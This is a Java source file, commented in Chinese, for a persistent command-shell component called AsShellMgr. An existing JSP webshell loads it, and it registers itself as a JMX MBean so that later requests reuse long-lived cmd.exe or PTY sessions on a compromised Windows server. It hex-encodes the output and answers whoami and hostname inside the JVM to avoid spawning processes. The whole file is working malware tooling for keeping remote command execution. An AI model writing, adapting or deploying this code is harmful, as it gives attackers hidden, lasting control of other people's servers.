import java.io.*;
import java.lang.management.ManagementFactory;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.locks.ReentrantLock;
import javax.management.*;

/**
 * JSP 常驻命令 Shell（JVM 内单例）。
 *
 * 由现有 JSP EVAL 壳用 defineClass 加载并调用 call()；自身注册到平台 MBeanServer，
 * 后续请求用 AsShellCall 通过 JMX invoke("exec", String[]) 复用同一个实例。
 * 因此 JSP 壳不需要任何修改，常驻状态也不依赖 JSP 的静态字段/类加载器。
 */
public class AsShellMgr extends Thread implements Callable<String>, DynamicMBean {
    private static final String ON = "aspartame:type=JSPPersistShell";
    private static final int OC = 4194304;
    private static final Random RD = new Random();
    private static final char[] HX = "0123456789abcdef".toCharArray();

    private String[] A;

    // 每条常驻 shell 的字段（主 MBean 实例不使用 p/o/q）。
    private Process p;
    private OutputStream o;
    private LinkedBlockingQueue<byte[]> q;
    private byte[] pd = new byte[0];
    private int pi = 0;
    private volatile boolean dead = false;
    private volatile boolean eof = false;
    private long ut = 0L;
    private String pt = "";
    private final ReentrantLock lk = new ReentrantLock();

    // 主 MBean 实例持有的会话表；shell 实例本身也是本类（Thread）。
    private final ConcurrentHashMap<String, AsShellMgr> SH = new ConcurrentHashMap<String, AsShellMgr>();

    public AsShellMgr(String[] A) {
        this.A = A;
    }

    /** 现有 JSP 壳通过 getConstructors()[0].newInstance(String[]) 后调用。 */
    public String call() {
        try {
            MBeanServer m = ManagementFactory.getPlatformMBeanServer();
            ObjectName n = new ObjectName(ON);
            if (m.isRegistered(n)) {
                boolean current = false;
                try {
                    MBeanInfo mi = m.getMBeanInfo(n);
                    MBeanOperationInfo[] ops = mi.getOperations();
                    boolean hasRead = false, hasSize = false, hasPty = false;
                    for (int i = 0; i < ops.length; i++) {
                        if ("streamRead".equals(ops[i].getName())) hasRead = true;
                        if ("streamSize".equals(ops[i].getName())) hasSize = true;
                        if ("streamPty".equals(ops[i].getName())) hasPty = true;
                    }
                    current = hasRead && hasSize && hasPty;
                } catch (Throwable t) { }
                if (current) {
                    Object r = m.invoke(n, "exec", new Object[]{A}, new String[]{"[Ljava.lang.String;"});
                    return String.valueOf(r);
                }
                try { m.unregisterMBean(n); } catch (Throwable t) { }
            }
            m.registerMBean(this, n);
            return execA(A);
        } catch (Throwable t) {
            return "ASPS:ERR:JMX:" + t.getClass().getSimpleName();
        }
    }

    /** JMX 入口：后续请求只下发很小的 AsShellCall，由它调用这里。 */
    public Object invoke(String op, Object[] params, String[] sig) {
        if ("exec".equals(op) && params != null && params.length > 0 && params[0] instanceof String[]) {
            return execA((String[]) params[0]);
        }
        return null;
    }

    public MBeanInfo getMBeanInfo() {
        MBeanOperationInfo op = new MBeanOperationInfo("exec", "exec",
                new MBeanParameterInfo[]{new MBeanParameterInfo("args", "[Ljava.lang.String;", "args")},
                "java.lang.String", MBeanOperationInfo.ACTION);
        MBeanOperationInfo sr = new MBeanOperationInfo("streamRead", "streamRead",
                new MBeanParameterInfo[]{new MBeanParameterInfo("args", "[Ljava.lang.String;", "args")},
                "java.lang.String", MBeanOperationInfo.ACTION);
        MBeanOperationInfo ss = new MBeanOperationInfo("streamSize", "streamSize",
                new MBeanParameterInfo[]{new MBeanParameterInfo("args", "[Ljava.lang.String;", "args")},
                "java.lang.String", MBeanOperationInfo.ACTION);
        MBeanOperationInfo sp = new MBeanOperationInfo("streamPty", "streamPty",
                new MBeanParameterInfo[]{new MBeanParameterInfo("args", "[Ljava.lang.String;", "args")},
                "java.lang.String", MBeanOperationInfo.ACTION);
        return new MBeanInfo("AsShellMgr", "JSP persistent shell", null, null,
                new MBeanOperationInfo[]{op, sr, ss, sp}, null);
    }

    public Object getAttribute(String a) { return null; }
    public void setAttribute(Attribute a) { }
    public AttributeList getAttributes(String[] a) { return new AttributeList(); }
    public AttributeList setAttributes(AttributeList a) { return new AttributeList(); }

    private String streamStart(String[] a) {
        try {
            if (a.length < 3) return "ASPS:ERR:BADREQ:1";
            String key = a[2];
            boolean pty = a.length >= 7 && "pty".equals(a[3]);
            long dl = System.currentTimeMillis() + 15000L;
            gc();
            AsShellMgr sp;
            try {
                if (pty) {
                    int cols = 120, rows = 30;
                    try { cols = Integer.parseInt(a[5]); } catch (Throwable t) { }
                    try { rows = Integer.parseInt(a[6]); } catch (Throwable t) { }
                    if (cols < 20 || cols > 500) cols = 120;
                    if (rows < 5 || rows > 200) rows = 30;
                    sp = getOrStartPty(key, dl, a[4], cols, rows);
                } else {
                    sp = getOrStart(key, dl);
                }
            } catch (Throwable t) {
                String m = String.valueOf(t.getMessage());
                m = m.replace('\r', ' ').replace('\n', ' ');
                return "ASPS:ERR:START:" + t.getClass().getSimpleName() + ":" + m;
            }
            if (sp == null) return "ASPS:ERR:UNSUPPORTED";
            if (!pty) {
                sp.o.write("prompt $P$G\r\n".getBytes("ISO-8859-1"));
                sp.o.flush();
            }
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            long rd = Math.min(dl, System.currentTimeMillis() + 800L);
            while (System.currentTimeMillis() < rd) {
                byte[] d = sp.nx(rd);
                if (d == null || d.length == 0) break;
                out.write(d, 0, d.length);
                if (out.size() > 1048576) break;
            }
            return "ASPS:OK:" + hex(out.toByteArray());
        } catch (Throwable t) {
            return "ASPS:ERR:IO:" + t.getClass().getSimpleName();
        }
    }

    private String streamSize(String[] a) {
        try {
            if (a.length < 5) return "ASPS:ERR:BADREQ:1";
            AsShellMgr sp = SH.get(a[2]);
            if (sp == null || sp.dead || sp.eof) return "ASPS:ERR:NOMGR";
            int cols = Integer.parseInt(a[3]);
            int rows = Integer.parseInt(a[4]);
            if (cols < 20 || cols > 500 || rows < 5 || rows > 200) return "ASPS:ERR:BADREQ:2";
            sp.o.write(("\u0000ASPRESIZE:" + cols + ":" + rows + "\n").getBytes("ISO-8859-1"));
            sp.o.flush();
            return "ASPS:OK:";
        } catch (Throwable t) {
            return "ASPS:ERR:IO:" + t.getClass().getSimpleName();
        }
    }

    private String streamRead(String[] a) {
        try {
            if (a.length < 4) return "ASPS:ERR:BADREQ:1";
            AsShellMgr sp = SH.get(a[2]);
            if (sp == null || sp.dead || sp.eof) return "ASPS:ERR:NOMGR";
            int wait;
            try {
                wait = Integer.parseInt(a[3]);
            } catch (Throwable t) {
                return "ASPS:ERR:BADREQ:2";
            }
            if (wait < 0) wait = 0;
            if (wait > 2000) wait = 2000;
            long dl = System.currentTimeMillis() + wait;
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            while (System.currentTimeMillis() < dl) {
                byte[] d = sp.nx(dl);
                if (d == null || d.length == 0) break;
                out.write(d, 0, d.length);
                if (out.size() > 1048576) break;
            }
            return "ASPS:OK:" + hex(out.toByteArray());
        } catch (Throwable t) {
            return "ASPS:ERR:IO:" + t.getClass().getSimpleName();
        }
    }

    private String streamIn(String[] a) {
        try {
            if (a.length < 4) return "ASPS:ERR:BADREQ:1";
            AsShellMgr sp = SH.get(a[2]);
            if (sp == null || sp.dead || sp.eof) return "ASPS:ERR:NOMGR";
            byte[] d = unhex(a[3]);
            if (d == null) return "ASPS:ERR:BADREQ:2";
            sp.o.write(d);
            sp.o.flush();
            return "ASPS:OK:";
        } catch (Throwable t) {
            return "ASPS:ERR:IO:" + t.getClass().getSimpleName();
        }
    }

    private String streamClose(String[] a) {
        if (a.length < 3) return "ASPS:ERR:BADREQ:1";
        AsShellMgr sp = SH.remove(a[2]);
        if (sp != null) sp.kill();
        return "ASPS:OK:";
    }

    private static byte[] unhex(String s) {
        if (s == null || (s.length() & 1) != 0) return null;
        byte[] b = new byte[s.length() / 2];
        for (int i = 0; i < b.length; i++) {
            int h = Character.digit(s.charAt(i * 2), 16);
            int l = Character.digit(s.charAt(i * 2 + 1), 16);
            if (h < 0 || l < 0) return null;
            b[i] = (byte) ((h << 4) | l);
        }
        return b;
    }

    private String execA(String[] a) {        try {
            if (a == null || a.length < 2) return "ASPS:ERR:BADREQ:1";
            if ("close".equals(a[1])) {
                if (a.length < 3) return "ASPS:ERR:BADREQ:2";
                AsShellMgr s = SH.remove(a[2]);
                if (s != null) s.kill();
                return "ASPS:OK:";
            }
            if ("streamStart".equals(a[1])) return streamStart(a);
            if ("streamRead".equals(a[1])) return streamRead(a);
            if ("streamSize".equals(a[1])) return streamSize(a);
            if ("streamIn".equals(a[1])) return streamIn(a);
            if ("streamClose".equals(a[1])) return streamClose(a);
            if (!"exec".equals(a[1])) return "ASPS:ERR:BADREQ:3";
            if (a.length < 6) return "ASPS:ERR:BADREQ:4";
            String key = a[2];
            if (key == null || key.length() == 0 || key.length() > 64) return "ASPS:ERR:BADREQ:5";
            String cs = a[5];
            if (cs == null || cs.length() == 0) cs = "GBK";
            int tm = 1000;
            try {
                tm = Integer.parseInt(a[4]);
            } catch (Throwable t) {
                return "ASPS:ERR:BADREQ:6";
            }
            if (tm < 1000) tm = 1000;
            if (tm > 120000) tm = 120000;
            long dl = System.currentTimeMillis() + tm;
            gc();

            AsShellMgr sp;
            try {
                sp = getOrStart(key, dl);
            } catch (Throwable t) {
                String m = String.valueOf(t.getMessage());
                m = m.replace('\r', ' ').replace('\n', ' ');
                return "ASPS:ERR:START:" + t.getClass().getSimpleName() + ":" + m;
            }
            if (sp == null) return "ASPS:ERR:UNSUPPORTED";

            // 终端把普通命令包装为 cd /d "cwd" && cmd；这两个命令不依赖 cwd，
            // 直接在 JVM 里返回，避免启动外部 exe（whoami.exe/hostname.exe）。
            String c0 = a[3].trim();
            if (c0.startsWith("cd /d \"")) {
                int q = c0.indexOf('"', 8);
                int j = c0.indexOf("\" && ", q);
                if (j > 0) c0 = c0.substring(j + 5).trim();
            }
            if ("whoami".equalsIgnoreCase(c0)) {
                String w = System.getenv("USERDOMAIN");
                String u = System.getProperty("user.name", "");
                if (w == null || w.length() == 0) w = u;
                else w = w + "\\" + u;
                sp.ut = System.currentTimeMillis();
                return "ASPS:OK:" + hex((w + "\r\n").getBytes("UTF-8"));
            }
            if ("hostname".equalsIgnoreCase(c0)) {
                String h = "";
                try {
                    h = java.net.InetAddress.getLocalHost().getHostName();
                } catch (Throwable t) {
                }
                sp.ut = System.currentTimeMillis();
                return "ASPS:OK:" + hex((h + "\r\n").getBytes("UTF-8"));
            }

            boolean lk = false;
            try {
                long w = dl - System.currentTimeMillis();
                if (w < 1) w = 1;
                lk = sp.lk.tryLock(w, TimeUnit.MILLISECONDS);
                if (!lk) return "ASPS:ERR:BUSY";
                sp.ut = System.currentTimeMillis();
                byte[] cb;
                try {
                    cb = a[3].getBytes(cs);
                } catch (Throwable t) {
                    return "ASPS:ERR:BADREQ:7";
                }
                String st = tok();
                String en = tok();
                byte[] cr = "\r\n".getBytes("ISO-8859-1");
                sp.o.write(("echo " + st).getBytes("ISO-8859-1"));
                sp.o.write(cr);
                sp.o.write(cb);
                sp.o.write(cr);
                sp.o.write(("echo " + en).getBytes("ISO-8859-1"));
                sp.o.write(cr);
                sp.o.flush();
                if (!sp.ru(st.getBytes("ISO-8859-1"), dl, false, null)) {
                    boolean e = sp.eof;
                    SH.remove(key);
                    sp.kill();
                    return e ? "ASPS:ERR:EOF:" : "ASPS:TIMEOUT:";
                }
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                boolean ok = sp.ru(en.getBytes("ISO-8859-1"), dl, true, out);
                byte[] ob = out.toByteArray();
                if (ob.length >= 2 && ob[0] == '\r' && ob[1] == '\n') {
                    byte[] t = new byte[ob.length - 2];
                    System.arraycopy(ob, 2, t, 0, t.length);
                    ob = t;
                }
                if (ob.length > 0 && sp.pt.length() > 0) {
                    String z = new String(ob, "ISO-8859-1");
                    z = z.replace(sp.pt, "");
                    ob = z.getBytes("ISO-8859-1");
                }
                if (!ok) {
                    boolean e = sp.eof;
                    SH.remove(key);
                    sp.kill();
                    return (e ? "ASPS:ERR:EOF:" : "ASPS:TIMEOUT:") + hex(ob);
                }
                if (out.size() >= OC) {
                    byte[] m = "\n[ASPS_TRUNCATED]\n".getBytes("ISO-8859-1");
                    byte[] t = new byte[ob.length + m.length];
                    System.arraycopy(ob, 0, t, 0, ob.length);
                    System.arraycopy(m, 0, t, ob.length, m.length);
                    ob = t;
                }
                return "ASPS:OK:" + hex(ob);
            } catch (Throwable t) {
                SH.remove(key);
                sp.kill();
                return "ASPS:ERR:IO:" + t.getClass().getSimpleName();
            } finally {
                if (lk) {
                    try {
                        sp.lk.unlock();
                    } catch (Throwable t) {
                    }
                }
            }
        } catch (Throwable t) {
            return "ASPS:ERR:IO:" + t.getClass().getSimpleName();
        }
    }

    private AsShellMgr getOrStart(String key, long dl) throws Exception {
        AsShellMgr s = SH.get(key);
        if (s != null && !s.dead && !s.eof) return s;
        synchronized (this) {
            s = SH.get(key);
            if (s != null && !s.dead && !s.eof) return s;
            if (s != null) {
                SH.remove(key);
                s.kill();
            }
            String os = System.getProperty("os.name", "");
            if (os == null || os.toLowerCase().indexOf("windows") < 0) return null;
            String cm = System.getenv("COMSPEC");
            if (cm == null || cm.length() == 0) cm = "cmd.exe";
            String prompt = tok();
            ProcessBuilder pb = new ProcessBuilder(new String[]{cm, "/D", "/Q", "/K", "prompt " + prompt});
            pb.redirectErrorStream(true);
            Process proc = pb.start();
            AsShellMgr n = new AsShellMgr(new String[]{"__SPAWN"});
            n.p = proc;
            n.o = proc.getOutputStream();
            n.q = new LinkedBlockingQueue<byte[]>(256);
            n.ut = System.currentTimeMillis();
            n.pt = prompt;
            n.setDaemon(true);
            n.start();
            if (!n.ru(prompt.getBytes("ISO-8859-1"), dl, false, null)) {
                n.kill();
                throw new Exception("prompt");
            }
            SH.put(key, n);
            return n;
        }
    }

    private AsShellMgr getOrStartPty(String key, long dl, String host, int cols, int rows) throws Exception {
        AsShellMgr s = SH.get(key);
        if (s != null && !s.dead && !s.eof) return s;
        synchronized (this) {
            s = SH.get(key);
            if (s != null && !s.dead && !s.eof) return s;
            if (s != null) {
                SH.remove(key);
                s.kill();
            }
            String os = System.getProperty("os.name", "");
            if (os == null || os.toLowerCase().indexOf("windows") < 0) return null;
            if (host == null || host.length() == 0) return null;
            File hf = new File(host);
            if (!hf.isFile()) throw new Exception("host");
            ProcessBuilder pb = new ProcessBuilder(new String[]{host, String.valueOf(cols), String.valueOf(rows)});
            File dir = hf.getParentFile();
            if (dir != null) pb.directory(dir);
            pb.redirectErrorStream(true);
            Process proc = pb.start();
            AsShellMgr n = new AsShellMgr(new String[]{"__SPAWN_PTY"});
            n.p = proc;
            n.o = proc.getOutputStream();
            n.q = new LinkedBlockingQueue<byte[]>(256);
            n.ut = System.currentTimeMillis();
            n.pt = "";
            n.setDaemon(true);
            n.start();
            SH.put(key, n);
            return n;
        }
    }

    /** shell 实例的读线程：stdout -> 队列。 */
    public void run() {
        byte[] b = new byte[8192];
        try {
            InputStream in = p.getInputStream();
            while (!dead) {
                int n = in.read(b);
                if (n < 0) break;
                if (n == 0) continue;
                byte[] d = new byte[n];
                System.arraycopy(b, 0, d, 0, n);
                while (!dead) {
                    try {
                        if (q.offer(d, 200, TimeUnit.MILLISECONDS)) break;
                    } catch (Throwable t) {
                        break;
                    }
                }
            }
        } catch (Throwable t) {
        }
        eof = true;
        try {
            q.offer(new byte[0]);
        } catch (Throwable t) {
        }
    }

    private void kill() {
        dead = true;
        try {
            p.destroy();
        } catch (Throwable t) {
        }
        try {
            o.close();
        } catch (Throwable t) {
        }
        try {
            p.getInputStream().close();
        } catch (Throwable t) {
        }
    }

    private byte[] nx(long dl) throws Exception {
        if (pi < pd.length) {
            byte[] d = new byte[pd.length - pi];
            System.arraycopy(pd, pi, d, 0, d.length);
            pi = pd.length;
            pd = new byte[0];
            return d;
        }
        long r = dl - System.currentTimeMillis();
        if (r <= 0) return null;
        return q.poll(r, TimeUnit.MILLISECONDS);
    }

    private boolean ru(byte[] tk, long dl, boolean col, ByteArrayOutputStream out) throws Exception {
        byte[] c = new byte[0];
        while (true) {
            byte[] d = nx(dl);
            if (d == null || d.length == 0) return false;
            byte[] a = new byte[c.length + d.length];
            System.arraycopy(c, 0, a, 0, c.length);
            System.arraycopy(d, 0, a, c.length, d.length);
            int i = ix(a, tk);
            if (i >= 0) {
                if (col && out != null && i > 0) {
                    int w = i;
                    if (out.size() + w > OC) w = OC - out.size();
                    if (w > 0) out.write(a, 0, w);
                }
                int pos = i + tk.length;
                int r = a.length - pos;
                if (r > 0) {
                    pd = new byte[r];
                    System.arraycopy(a, pos, pd, 0, r);
                } else {
                    pd = new byte[0];
                }
                pi = 0;
                return true;
            }
            int keep = tk.length - 1;
            if (keep < 0) keep = 0;
            int n = a.length - keep;
            if (n > 0) {
                if (col && out != null) {
                    int w = n;
                    if (out.size() + w > OC) w = OC - out.size();
                    if (w > 0) out.write(a, 0, w);
                }
                byte[] t = new byte[keep];
                System.arraycopy(a, n, t, 0, keep);
                c = t;
            } else {
                c = a;
            }
        }
    }

    private static int ix(byte[] a, byte[] b) {
        int n = a.length - b.length;
        for (int i = 0; i <= n; i++) {
            int j = 0;
            while (j < b.length && a[i + j] == b[j]) j++;
            if (j == b.length) return i;
        }
        return -1;
    }

    private static String tok() {
        return "__ASP" + Long.toHexString(RD.nextLong() & 0x7fffffffffffffffL) + "__";
    }

    private static String hex(byte[] b) {
        char[] o = new char[b.length * 2];
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 255;
            o[i * 2] = HX[v >> 4];
            o[i * 2 + 1] = HX[v & 15];
        }
        return new String(o);
    }

    private void gc() {
        long now = System.currentTimeMillis();
        Iterator<Map.Entry<String, AsShellMgr>> it = SH.entrySet().iterator();
        while (it.hasNext()) {
            Map.Entry<String, AsShellMgr> e = it.next();
            AsShellMgr s = e.getValue();
            if ((s.eof || s.dead || now - s.ut > 1800000L) && s.lk.tryLock()) {
                try {
                    it.remove();
                    s.kill();
                } finally {
                    s.lk.unlock();
                }
            }
        }
        while (SH.size() > 8) {
            String dk = null;
            long dt = Long.MAX_VALUE;
            for (Map.Entry<String, AsShellMgr> e : SH.entrySet()) {
                AsShellMgr s = e.getValue();
                if (s.lk.tryLock()) {
                    try {
                        if (s.ut < dt) {
                            dt = s.ut;
                            dk = e.getKey();
                        }
                    } finally {
                        s.lk.unlock();
                    }
                }
            }
            if (dk == null) break;
            AsShellMgr s = SH.remove(dk);
            if (s != null && s.lk.tryLock()) {
                try {
                    s.kill();
                } finally {
                    s.lk.unlock();
                }
            }
        }
    }
}
